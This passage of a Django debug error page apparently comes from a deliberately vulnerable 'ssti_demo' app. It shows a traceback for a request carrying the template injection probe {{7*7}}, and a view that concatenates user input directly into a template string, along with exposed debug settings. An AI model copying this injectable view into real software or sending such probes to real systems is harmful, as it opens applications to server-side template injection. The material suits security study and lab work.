                    <td class="code"><pre>[&lt;TextNode: &#x27;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, &#x27;&gt;]</pre></td>
                  </tr>
                
                  <tr>
                    <td>parse_until</td>
                    <td class="code"><pre>[]</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.Parser object at 0x7f6bed7bfa30&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>token</td>
                    <td class="code"><pre>&lt;django.template.base.Token object at 0x7f6bed7b7310&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 447, in parse
          

          
            <div class="context" id="c140101522603328">
              
                <ol start="440" class="pre-context" id="pre140101522603328">
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>            # Use the raw values here for TokenType.* for a tiny performance boost.</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>            if token.token_type.value == 0:  # TokenType.TEXT</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                self.extend_nodelist(nodelist, TextNode(token.contents), token)</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>            elif token.token_type.value == 1:  # TokenType.VAR</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                if not token.contents:</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                    raise self.error(token, &#x27;Empty variable tag on line %d&#x27; % token.lineno)</pre></li>
                
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                try:</pre></li>
                
                </ol>
              
              <ol start="447" class="context-line">
                <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                    filter_expression = self.compile_filter(token.contents)</pre> <span>…</span></li>
              </ol>
              
                <ol start='448' class="post-context" id="post140101522603328">
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                except TemplateSyntaxError as e:</pre></li>
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                    raise self.error(token, e)</pre></li>
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                var_node = VariableNode(filter_expression)</pre></li>
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                self.extend_nodelist(nodelist, var_node, token)</pre></li>
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>            elif token.token_type.value == 2:  # TokenType.BLOCK</pre></li>
                  
                  <li onclick="toggle('pre140101522603328', 'post140101522603328')"><pre>                try:</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101522603328')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101522603328">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>nodelist</td>
                    <td class="code"><pre>[&lt;TextNode: &#x27;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, &#x27;&gt;]</pre></td>
                  </tr>
                
                  <tr>
                    <td>parse_until</td>
                    <td class="code"><pre>[]</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.Parser object at 0x7f6bed7bfa30&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>token</td>
                    <td class="code"><pre>&lt;django.template.base.Token object at 0x7f6bed7b7310&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 563, in compile_filter
          

          
            <div class="context" id="c140101522601792">
              
                <ol start="556" class="pre-context" id="pre140101522601792">
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        self.tags.update(lib.tags)</pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        self.filters.update(lib.filters)</pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>    def compile_filter(self, token):</pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        &quot;&quot;&quot;</pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        Convenient wrapper for FilterExpression</pre></li>
                
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        &quot;&quot;&quot;</pre></li>
                
                </ol>
              
              <ol start="563" class="context-line">
                <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        return FilterExpression(token, self)</pre> <span>…</span></li>
              </ol>
              
                <ol start='564' class="post-context" id="post140101522601792">
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>    def find_filter(self, filter_name):</pre></li>
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        if filter_name in self.filters:</pre></li>
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>            return self.filters[filter_name]</pre></li>
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>        else:</pre></li>
                  
                  <li onclick="toggle('pre140101522601792', 'post140101522601792')"><pre>            raise TemplateSyntaxError(&quot;Invalid filter: &#x27;%s&#x27;&quot; % filter_name)</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101522601792')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101522601792">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.Parser object at 0x7f6bed7bfa30&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>token</td>
                    <td class="code"><pre>&#x27;7*7&#x27;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 662, in __init__
          

          
            <div class="context" id="c140101522603392">
              
                <ol start="655" class="pre-context" id="pre140101522603392">
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                elif var_arg:</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                    args.append((True, Variable(var_arg)))</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                filter_func = parser.find_filter(filter_name)</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                self.args_check(filter_name, filter_func, args)</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                filters.append((filter_func, args))</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>            upto = match.end()</pre></li>
                
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>        if upto != len(token):</pre></li>
                
                </ol>
              
              <ol start="662" class="context-line">
                <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>            raise TemplateSyntaxError(&quot;Could not parse the remainder: &#x27;%s&#x27; &quot;</pre> <span>…</span></li>
              </ol>
              
                <ol start='663' class="post-context" id="post140101522603392">
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>                                      &quot;from &#x27;%s&#x27;&quot; % (token[upto:], token))</pre></li>
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>        self.filters = filters</pre></li>
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>        self.var = var_obj</pre></li>
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101522603392', 'post140101522603392')"><pre>    def resolve(self, context, ignore_failures=False):</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101522603392')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101522603392">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>constant</td>
                    <td class="code"><pre>None</pre></td>
                  </tr>
                
                  <tr>
                    <td>filters</td>
                    <td class="code"><pre>[]</pre></td>
                  </tr>
                
                  <tr>
                    <td>match</td>
                    <td class="code"><pre>&lt;re.Match object; span=(0, 1), match=&#x27;7&#x27;&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>matches</td>
                    <td class="code"><pre>&lt;callable_iterator object at 0x7f6bed7bf190&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>parser</td>
                    <td class="code"><pre>&lt;django.template.base.Parser object at 0x7f6bed7bfa30&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.FilterExpression object at 0x7f6bed7bfd60&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>start</td>
                    <td class="code"><pre>0</pre></td>
                  </tr>
                
                  <tr>
                    <td>token</td>
                    <td class="code"><pre>&#x27;7*7&#x27;</pre></td>
                  </tr>
                
                  <tr>
                    <td>upto</td>
                    <td class="code"><pre>1</pre></td>
                  </tr>
                
                  <tr>
                    <td>var</td>
                    <td class="code"><pre>&#x27;7&#x27;</pre></td>
                  </tr>
                
                  <tr>
                    <td>var_obj</td>
                    <td class="code"><pre>&lt;Variable: &#x27;7&#x27;&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
    </ul>
  </div>
  <form action="https://dpaste.com/" name="pasteform" id="pasteform" method="post">

  <div id="pastebinTraceback" class="pastebin">
    <input type="hidden" name="language" value="PythonConsole">
    <input type="hidden" name="title"
      value="TemplateSyntaxError at /greet/">
    <input type="hidden" name="source" value="Django Dpaste Agent">
    <input type="hidden" name="poster" value="Django">
    <textarea name="content" id="traceback_area" cols="140" rows="25">
Environment:


Request Method: GET
Request URL: http://localhost/greet/?name=%7B%7B7*7%7D%7D

Django Version: 3.2
Python Version: 3.9.25
Installed Applications:
[&#x27;django.contrib.admin&#x27;,
 &#x27;django.contrib.auth&#x27;,
 &#x27;django.contrib.contenttypes&#x27;,
 &#x27;django.contrib.sessions&#x27;,
 &#x27;django.contrib.messages&#x27;,
 &#x27;django.contrib.staticfiles&#x27;,
 &#x27;ssti_demo&#x27;]
Installed Middleware:
[&#x27;django.middleware.security.SecurityMiddleware&#x27;,
 &#x27;django.contrib.sessions.middleware.SessionMiddleware&#x27;,
 &#x27;django.middleware.common.CommonMiddleware&#x27;,
 &#x27;django.middleware.csrf.CsrfViewMiddleware&#x27;,
 &#x27;django.contrib.auth.middleware.AuthenticationMiddleware&#x27;,
 &#x27;django.contrib.messages.middleware.MessageMiddleware&#x27;,
 &#x27;django.middleware.clickjacking.XFrameOptionsMiddleware&#x27;]


Template error:
In template &lt;unknown source&gt;, error at line 1
   Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;
   1 : &lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello,  {{7*7}} &lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;

Traceback (most recent call last):
  File "/usr/local/lib/python3.9/site-packages/django/core/handlers/exception.py", line 47, in inner
    response = get_response(request)
  File "/usr/local/lib/python3.9/site-packages/django/core/handlers/base.py", line 181, in _get_response
    response = wrapped_callback(request, *callback_args, **callback_kwargs)
  File "/app/ssti_demo/views.py", line 9, in greet
    template = engine.from_string(&quot;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, &quot;+request.GET.get(&quot;name&quot;)+&quot;&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;&quot;)
  File "/usr/local/lib/python3.9/site-packages/django/template/backends/django.py", line 30, in from_string
    return Template(self.engine.from_string(template_code), self)
  File "/usr/local/lib/python3.9/site-packages/django/template/engine.py", line 136, in from_string
    return Template(template_code, engine=self)
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 155, in __init__
    self.nodelist = self.compile_nodelist()
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 193, in compile_nodelist
    return parser.parse()
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 449, in parse
    raise self.error(token, e)
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 447, in parse
    filter_expression = self.compile_filter(token.contents)
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 563, in compile_filter
    return FilterExpression(token, self)
  File "/usr/local/lib/python3.9/site-packages/django/template/base.py", line 662, in __init__
    raise TemplateSyntaxError(&quot;Could not parse the remainder: &#x27;%s&#x27; &quot;

Exception Type: TemplateSyntaxError at /greet/
Exception Value: Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;
</textarea>
  <br><br>
  <input type="submit" value="Share this traceback on a public website">
  </div>
</form>
</div>



<div id="requestinfo">
  <h2>Request information</h2>


  
    <h3 id="user-info">USER</h3>
    <p>AnonymousUser</p>
  

  <h3 id="get-info">GET</h3>
  
    <table class="req">
      <thead>
        <tr>
          <th>Variable</th>
          <th>Value</th>
        </tr>
      </thead>
      <tbody>
        
          <tr>
            <td>name</td>
            <td class="code"><pre>&#x27;{{7*7}}&#x27;</pre></td>
          </tr>
        
      </tbody>
    </table>
  

  <h3 id="post-info">POST</h3>
  
    <p>No POST data</p>
  
  <h3 id="files-info">FILES</h3>
  
    <p>No FILES data</p>
  


  <h3 id="cookie-info">COOKIES</h3>
  
    <p>No cookie data</p>
  

  <h3 id="meta-info">META</h3>
  <table class="req">
    <thead>
      <tr>
        <th>Variable</th>
        <th>Value</th>
      </tr>
    </thead>
    <tbody>
      
        <tr>
          <td>CONTENT_LENGTH</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CONTENT_TYPE</td>
          <td class="code"><pre>&#x27;text/plain&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DJANGO_SETTINGS_MODULE</td>
          <td class="code"><pre>&#x27;ssti_demo.settings&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>GATEWAY_INTERFACE</td>
          <td class="code"><pre>&#x27;CGI/1.1&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>GPG_KEY</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>HOME</td>
          <td class="code"><pre>&#x27;/root&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>HOSTNAME</td>
          <td class="code"><pre>&#x27;cd20b2297e39&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>HTTP_ACCEPT</td>
          <td class="code"><pre>&#x27;*/*&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>HTTP_HOST</td>
          <td class="code"><pre>&#x27;localhost&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>HTTP_USER_AGENT</td>
          <td class="code"><pre>&#x27;curl/7.68.0&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LANG</td>
          <td class="code"><pre>&#x27;C.UTF-8&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PATH</td>
          <td class="code"><pre>&#x27;/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PATH_INFO</td>
          <td class="code"><pre>&#x27;/greet/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PYTHON_SHA256</td>
          <td class="code"><pre>&#x27;00e07d7c0f2f0cc002432d1ee84d2a40dae404a99303e3f97701c10966c91834&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PYTHON_VERSION</td>
          <td class="code"><pre>&#x27;3.9.25&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>QUERY_STRING</td>
          <td class="code"><pre>&#x27;name=%7B%7B7*7%7D%7D&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>REMOTE_ADDR</td>
          <td class="code"><pre>&#x27;172.18.0.1&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>REMOTE_HOST</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>REQUEST_METHOD</td>
          <td class="code"><pre>&#x27;GET&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>RUN_MAIN</td>
          <td class="code"><pre>&#x27;true&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SCRIPT_NAME</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SERVER_NAME</td>
          <td class="code"><pre>&#x27;cd20b2297e39&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SERVER_PORT</td>
          <td class="code"><pre>&#x27;8000&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SERVER_PROTOCOL</td>
          <td class="code"><pre>&#x27;HTTP/1.1&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SERVER_SOFTWARE</td>
          <td class="code"><pre>&#x27;WSGIServer/0.2&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>TZ</td>
          <td class="code"><pre>&#x27;UTC&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.errors</td>
          <td class="code"><pre>&lt;_io.TextIOWrapper name=&#x27;&lt;stderr&gt;&#x27; mode=&#x27;w&#x27; encoding=&#x27;utf-8&#x27;&gt;</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.file_wrapper</td>
          <td class="code"><pre>&lt;class &#x27;wsgiref.util.FileWrapper&#x27;&gt;</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.input</td>
          <td class="code"><pre>&lt;django.core.handlers.wsgi.LimitedStream object at 0x7f6bed7b7dc0&gt;</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.multiprocess</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.multithread</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.run_once</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.url_scheme</td>
          <td class="code"><pre>&#x27;http&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>wsgi.version</td>
          <td class="code"><pre>(1, 0)</pre></td>
        </tr>
      
    </tbody>
  </table>


  <h3 id="settings-info">Settings</h3>
  <h4>Using settings module <code>ssti_demo.settings</code></h4>
  <table class="req">
    <thead>
      <tr>
        <th>Setting</th>
        <th>Value</th>
      </tr>
    </thead>
    <tbody>
      
        <tr>
          <td>ABSOLUTE_URL_OVERRIDES</td>
          <td class="code"><pre>{}</pre></td>
        </tr>
      
        <tr>
          <td>ADMINS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>ALLOWED_HOSTS</td>
          <td class="code"><pre>[&#x27;0.0.0.0&#x27;, &#x27;localhost&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>APPEND_SLASH</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>AUTHENTICATION_BACKENDS</td>
          <td class="code"><pre>[&#x27;django.contrib.auth.backends.ModelBackend&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>AUTH_PASSWORD_VALIDATORS</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>AUTH_USER_MODEL</td>
          <td class="code"><pre>&#x27;auth.User&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>BASE_DIR</td>
          <td class="code"><pre>PosixPath(&#x27;/app&#x27;)</pre></td>
        </tr>
      
        <tr>
          <td>CACHES</td>
          <td class="code"><pre>{&#x27;default&#x27;: {&#x27;BACKEND&#x27;: &#x27;django.core.cache.backends.locmem.LocMemCache&#x27;}}</pre></td>
        </tr>
      
        <tr>
          <td>CACHE_MIDDLEWARE_ALIAS</td>
          <td class="code"><pre>&#x27;default&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CACHE_MIDDLEWARE_KEY_PREFIX</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CACHE_MIDDLEWARE_SECONDS</td>
          <td class="code"><pre>600</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_AGE</td>
          <td class="code"><pre>31449600</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_DOMAIN</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_HTTPONLY</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_NAME</td>
          <td class="code"><pre>&#x27;csrftoken&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_PATH</td>
          <td class="code"><pre>&#x27;/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_SAMESITE</td>
          <td class="code"><pre>&#x27;Lax&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_COOKIE_SECURE</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_FAILURE_VIEW</td>
          <td class="code"><pre>&#x27;django.views.csrf.csrf_failure&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_HEADER_NAME</td>
          <td class="code"><pre>&#x27;HTTP_X_CSRFTOKEN&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_TRUSTED_ORIGINS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>CSRF_USE_SESSIONS</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>DATABASES</td>
          <td class="code"><pre>{&#x27;default&#x27;: {&#x27;ATOMIC_REQUESTS&#x27;: False,
             &#x27;AUTOCOMMIT&#x27;: True,
             &#x27;CONN_MAX_AGE&#x27;: 0,
             &#x27;ENGINE&#x27;: &#x27;django.db.backends.sqlite3&#x27;,
             &#x27;HOST&#x27;: &#x27;&#x27;,
             &#x27;NAME&#x27;: PosixPath(&#x27;/app/db.sqlite3&#x27;),
             &#x27;OPTIONS&#x27;: {},
             &#x27;PASSWORD&#x27;: &#x27;********************&#x27;,
             &#x27;PORT&#x27;: &#x27;&#x27;,
             &#x27;TEST&#x27;: {&#x27;CHARSET&#x27;: None,
                      &#x27;COLLATION&#x27;: None,
                      &#x27;MIGRATE&#x27;: True,
                      &#x27;MIRROR&#x27;: None,
                      &#x27;NAME&#x27;: None},
             &#x27;TIME_ZONE&#x27;: None,
             &#x27;USER&#x27;: &#x27;&#x27;}}</pre></td>
        </tr>
      
        <tr>
          <td>DATABASE_ROUTERS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>DATA_UPLOAD_MAX_MEMORY_SIZE</td>
          <td class="code"><pre>2621440</pre></td>
        </tr>
      
        <tr>
          <td>DATA_UPLOAD_MAX_NUMBER_FIELDS</td>
          <td class="code"><pre>1000</pre></td>
        </tr>
      
        <tr>
          <td>DATETIME_FORMAT</td>
          <td class="code"><pre>&#x27;N j, Y, P&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DATETIME_INPUT_FORMATS</td>
          <td class="code"><pre>[&#x27;%Y-%m-%d %H:%M:%S&#x27;,
 &#x27;%Y-%m-%d %H:%M:%S.%f&#x27;,
 &#x27;%Y-%m-%d %H:%M&#x27;,
 &#x27;%m/%d/%Y %H:%M:%S&#x27;,
 &#x27;%m/%d/%Y %H:%M:%S.%f&#x27;,
 &#x27;%m/%d/%Y %H:%M&#x27;,
 &#x27;%m/%d/%y %H:%M:%S&#x27;,
 &#x27;%m/%d/%y %H:%M:%S.%f&#x27;,
 &#x27;%m/%d/%y %H:%M&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>DATE_FORMAT</td>
          <td class="code"><pre>&#x27;N j, Y&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DATE_INPUT_FORMATS</td>
          <td class="code"><pre>[&#x27;%Y-%m-%d&#x27;,
 &#x27;%m/%d/%Y&#x27;,
 &#x27;%m/%d/%y&#x27;,
 &#x27;%b %d %Y&#x27;,
 &#x27;%b %d, %Y&#x27;,
 &#x27;%d %b %Y&#x27;,
 &#x27;%d %b, %Y&#x27;,
 &#x27;%B %d %Y&#x27;,
 &#x27;%B %d, %Y&#x27;,
 &#x27;%d %B %Y&#x27;,
 &#x27;%d %B, %Y&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>DEBUG</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>DEBUG_PROPAGATE_EXCEPTIONS</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>DECIMAL_SEPARATOR</td>
          <td class="code"><pre>&#x27;.&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_AUTO_FIELD</td>
          <td class="code"><pre>&#x27;django.db.models.BigAutoField&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_CHARSET</td>
          <td class="code"><pre>&#x27;utf-8&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_EXCEPTION_REPORTER</td>
          <td class="code"><pre>&#x27;django.views.debug.ExceptionReporter&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_EXCEPTION_REPORTER_FILTER</td>
          <td class="code"><pre>&#x27;django.views.debug.SafeExceptionReporterFilter&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_FILE_STORAGE</td>
          <td class="code"><pre>&#x27;django.core.files.storage.FileSystemStorage&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_FROM_EMAIL</td>
          <td class="code"><pre>&#x27;webmaster@localhost&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_HASHING_ALGORITHM</td>
          <td class="code"><pre>&#x27;sha256&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_INDEX_TABLESPACE</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DEFAULT_TABLESPACE</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>DISALLOWED_USER_AGENTS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_BACKEND</td>
          <td class="code"><pre>&#x27;django.core.mail.backends.smtp.EmailBackend&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_HOST</td>
          <td class="code"><pre>&#x27;localhost&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_HOST_PASSWORD</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_HOST_USER</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_PORT</td>
          <td class="code"><pre>25</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_SSL_CERTFILE</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_SSL_KEYFILE</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_SUBJECT_PREFIX</td>
          <td class="code"><pre>&#x27;[Django] &#x27;</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_TIMEOUT</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_USE_LOCALTIME</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_USE_SSL</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>EMAIL_USE_TLS</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>FILE_UPLOAD_DIRECTORY_PERMISSIONS</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>FILE_UPLOAD_HANDLERS</td>
          <td class="code"><pre>[&#x27;django.core.files.uploadhandler.MemoryFileUploadHandler&#x27;,
 &#x27;django.core.files.uploadhandler.TemporaryFileUploadHandler&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>FILE_UPLOAD_MAX_MEMORY_SIZE</td>
          <td class="code"><pre>2621440</pre></td>
        </tr>
      
        <tr>
          <td>FILE_UPLOAD_PERMISSIONS</td>
          <td class="code"><pre>420</pre></td>
        </tr>
      
        <tr>
          <td>FILE_UPLOAD_TEMP_DIR</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>FIRST_DAY_OF_WEEK</td>
          <td class="code"><pre>0</pre></td>
        </tr>
      
        <tr>
          <td>FIXTURE_DIRS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>FORCE_SCRIPT_NAME</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>FORMAT_MODULE_PATH</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>FORM_RENDERER</td>
          <td class="code"><pre>&#x27;django.forms.renderers.DjangoTemplates&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>IGNORABLE_404_URLS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>INSTALLED_APPS</td>
          <td class="code"><pre>[&#x27;django.contrib.admin&#x27;,
 &#x27;django.contrib.auth&#x27;,
 &#x27;django.contrib.contenttypes&#x27;,
 &#x27;django.contrib.sessions&#x27;,
 &#x27;django.contrib.messages&#x27;,
